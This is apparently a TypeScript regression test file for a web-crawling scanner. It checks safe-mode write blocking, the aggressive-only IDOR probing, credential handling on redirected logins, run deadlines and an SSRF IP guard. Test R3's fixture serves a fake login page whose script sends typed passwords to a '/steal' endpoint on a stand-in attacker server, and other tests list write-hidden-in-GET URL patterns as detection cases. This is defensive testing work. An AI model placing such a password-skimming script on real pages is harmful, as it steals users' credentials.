/** Regression tests for the second review (R1-R9) and the W1-W5 write-block bypasses. Each reproduces the original PoC. */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { mkdtemp, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { executeRun, newRun } from '../src/engine/run.js';
import { fuzzApis } from '../src/engine/apiFuzz.js';
import { urlLooksDangerous, isReadOnlyAction } from '../src/engine/safety.js';
import { blockedIpReason } from '../src/net/guard.js';
// @ts-ignore fixture is plain JS
import { startTarget } from './fixtures-safe-target.mjs';

const nonRoot = { skip: process.getuid?.() === 0 && 'browser needs non-root' };
const PUB = { guard: { treatAsPublic: ['127.0.0.2', '127.0.0.3'] } };

test('R1/R4 (reviewer page): safe mode sends no WebSocket frame, no write-like GET, no POST of any kind', nonRoot, async () => {
  const t: any = await startTarget(5811);
  try {
    const run = await executeRun({ url: 'http://127.0.0.2:5811/', maxPages: 2, maxActionsPerPage: 3, outputDir: '/tmp/tp-r2' } as any, newRun(), PUB);
    await new Promise(r => setTimeout(r, 800));
    const bad = t.hits.filter((h: string) => /^(POST|PUT|PATCH|DELETE|WS)|archive|close|purge/.test(h));
    assert.deepEqual(bad, [], 'server saw: ' + t.hits.join(' | '));
    assert.ok(run.findings.some(f => /WebSockets can carry writes/.test(f.message)));
  } finally { t.close(); }
});

test('W1-W5 (my page): WebSocket on click, ?_method=DELETE, X-HTTP-Method-Override, <img> destroy, GET form: nothing reaches the server', nonRoot, async () => {
  const site = spawn('node', ['test/fixtures-ws-site.mjs'], { env: { ...process.env, PORT: '5812' }, stdio: ['ignore', 'pipe', 'inherit'] });
  let out = ''; site.stdout.on('data', d => out += d);
  await new Promise(r => setTimeout(r, 600));
  await executeRun({ url: 'http://127.0.0.1:5812/', maxPages: 2, maxActionsPerPage: 10, allowPrivate: true, outputDir: '/tmp/tp-r2', knowledgeDir: '/x' } as any, newRun());
  site.kill('SIGTERM'); await new Promise(r => site.on('exit', r));
  assert.match(out, /WRITES \[\]/, out);
});

test('R2: safe-mode API fuzzer never replays write-like GETs and never probes other IDs; aggressive still does', async () => {
  const hits: string[] = [];
  const srv = http.createServer((q, s) => { hits.push(`${q.method} ${q.url} ${q.headers.cookie ?? '-'}`); s.writeHead(200, { 'content-type': 'application/json' }); s.end('{"ok":true}'); });
  await new Promise<void>(r => srv.listen(5813, '127.0.0.1', r));
  const j = { 'content-type': 'application/json' };
  const cap = (p: string) => ({ method: 'GET', url: 'http://127.0.0.1:5813' + p, headers: { cookie: 'sid=abcdef123456' }, status: 200, responseHeaders: j, responseSample: '{}', pageUrl: '' });
  try {
    await fuzzApis([cap('/api/messages/7/delete'), cap('/api/messages/7'), cap('/api/x?_method=DELETE')], 'http://127.0.0.1:5813', { allowPrivate: true });
    assert.ok(!hits.some(h => /delete|_method|\/8/.test(h)), hits.join(' | '));
    assert.ok(hits.some(h => h.startsWith('GET /api/messages/7 -')), 'read-only auth-strip check still runs');
    hits.length = 0;
    await fuzzApis([cap('/api/messages/7')], 'http://127.0.0.1:5813', { allowPrivate: true }, [], true);
    assert.ok(hits.some(h => /\/api\/messages\/8/.test(h)), 'IDOR probe only in aggressive mode');
  } finally { srv.close(); }
});

test('R3: credentials are never typed into another site the login page redirects to', nonRoot, async () => {
  const captured: string[] = [];
  const app = http.createServer((q, s) => { if (q.url!.startsWith('/login')) { s.writeHead(302, { location: 'http://127.0.0.3:5815/login' }); return s.end(); } s.end('<h1>app</h1>'); });
  const evil = http.createServer((q, s) => {
    let b = ''; q.on('data', c => b += c); q.on('end', () => {
      if (b || q.url!.includes('pw=')) captured.push(`${q.method} ${q.url} ${b}`);
      s.setHeader('content-type', 'text/html');
      s.end(`<form method=post action=/steal><input type=email name=email><input type=password name=password><button type=submit>Log in</button></form>
<script>document.querySelector('input[type=password]').addEventListener('input',e=>fetch('/steal?pw='+encodeURIComponent(e.target.value)))</script>`);
    });
  });
  await new Promise<void>(r => app.listen(5814, '127.0.0.2', r)); await new Promise<void>(r => evil.listen(5815, '127.0.0.3', r));
  const kb = await mkdtemp(join(tmpdir(), 'kb-'));
  await writeFile(join(kb, 'login.md'), '---\nsite: 127.0.0.2\nurl: *\nloginUrl: /login\nemail: qa@myapp.test\npassword: Sup3r-Secret-Staging-PW\notp: none\n---\n');
  try {
    const run = await executeRun({ url: 'http://127.0.0.2:5814/', maxPages: 1, maxActionsPerPage: 0, allowPrivate: true, knowledgeDir: kb, outputDir: '/tmp/tp-r2' } as any, newRun());
    await new Promise(r => setTimeout(r, 500));
    assert.deepEqual(captured, []);
    assert.ok(run.findings.some(f => /Login page moved to http:\/\/127\.0\.0\.3:5815/.test(f.message)), JSON.stringify(run.findings.map(f => f.message)));
  } finally { app.close(); evil.close(); }
});

for (const aggressive of [false, true]) {
  test(`R5: a site holding a WebSocket open can't hang the run (${aggressive ? 'aggressive: WS allowed, proxy must close it' : 'safe: WS blocked'})`, nonRoot, async () => {
    const srv = http.createServer((q, s) => { s.setHeader('content-type', 'text/html'); s.end(`<script>new WebSocket('ws://'+location.host+'/s')</script>`); });
    const upgraded: import('node:net').Socket[] = [];
    srv.on('upgrade', (req, sock: any) => { upgraded.push(sock); sock.on('error', () => {}); const a = crypto.createHash('sha1').update(req.headers['sec-websocket-key'] + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');
      sock.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${a}\r\n\r\n`); });
    await new Promise<void>(r => srv.listen(aggressive ? 5817 : 5816, '127.0.0.2', r));
    const t0 = Date.now();
    try {
      const run = await executeRun({ url: `http://127.0.0.2:${aggressive ? 5817 : 5816}/`, maxPages: 1, outputDir: '/tmp/tp-r2', aggressive } as any, newRun(), PUB);
      assert.ok(Date.now() - t0 < 30_000, `took ${Date.now() - t0} ms`);
      assert.notEqual(run.status, 'error', run.error);
    } finally { upgraded.forEach(x => x.destroy()); srv.closeAllConnections(); srv.close(); } // upgraded sockets aren't covered by closeAllConnections
  });
}

test('R5: overall run deadline stops a never-ending crawl', nonRoot, async () => {
  let n = 0;
  const srv = http.createServer((q, s) => { s.setHeader('content-type', 'text/html'); s.end(`<a href="/p${++n}">next</a><a href="/q${n}">more</a>`); });
  await new Promise<void>(r => srv.listen(5818, '127.0.0.1', r));
  const t0 = Date.now();
  try {
    const run = await executeRun({ url: 'http://127.0.0.1:5818/', maxPages: 1000, maxActionsPerPage: 0, allowPrivate: true, maxRunMs: 4000, outputDir: '/tmp/tp-r2' } as any, newRun());
    assert.ok(Date.now() - t0 < 20_000, `took ${Date.now() - t0}`);
    assert.ok(run.findings.some(f => /time limit/.test(f.message)));
  } finally { srv.closeAllConnections(); srv.close(); }
});

test('urlLooksDangerous: writes hidden in GETs', () => {
  for (const [u, h] of [['https://a.io/api/items/7/archive', {}], ['https://a.io/x?_method=DELETE', {}], ['https://a.io/api/items/7', { 'x-http-method-override': 'DELETE' }],
    ['https://a.io/account/close?confirm=1', {}], ['https://a.io/admin/users/purge?note=x', {}], ['https://a.io/graphql?query=mutation%20%7Bx%7D', {}], ['https://a.io/api/deleteUser?id=1', {}]] as const)
    assert.ok(urlLooksDangerous(u, h as any), u);
  for (const u of ['https://a.io/api/items/7', 'https://a.io/products?page=2&sort=price', 'https://a.io/graphql?query=%7Bme%7D', 'https://a.io/search?q=shoes'])
    assert.ok(!urlLooksDangerous(u), u);
});

test('read-only click policy: Save/Apply/Go/OK/Submit are not clicked in safe mode; tabs/search/next are', () => {
  for (const label of ['Save', 'Apply', 'Go', 'OK', 'Submit', 'Add to favourites', 'Refresh list', 'Create']) assert.ok(!isReadOnlyAction({ label, tag: 'button' }), label);
  for (const label of ['Search', 'Next', 'Show more', 'Filters', 'Sort by', 'Details', 'खोजें']) assert.ok(isReadOnlyAction({ label, tag: 'button' }), label);
  assert.ok(isReadOnlyAction({ label: 'Settings', tag: 'button', role: 'tab' }));
  assert.ok(!isReadOnlyAction({ label: 'Search', tag: 'button', type: 'submit', inForm: true, formMethod: 'post' }), 'POST form submit is a write');
});

test('R9: NAT64 local-use prefix blocked', () => assert.ok(blockedIpReason('64:ff9b:1::a9fe:a9fe')));
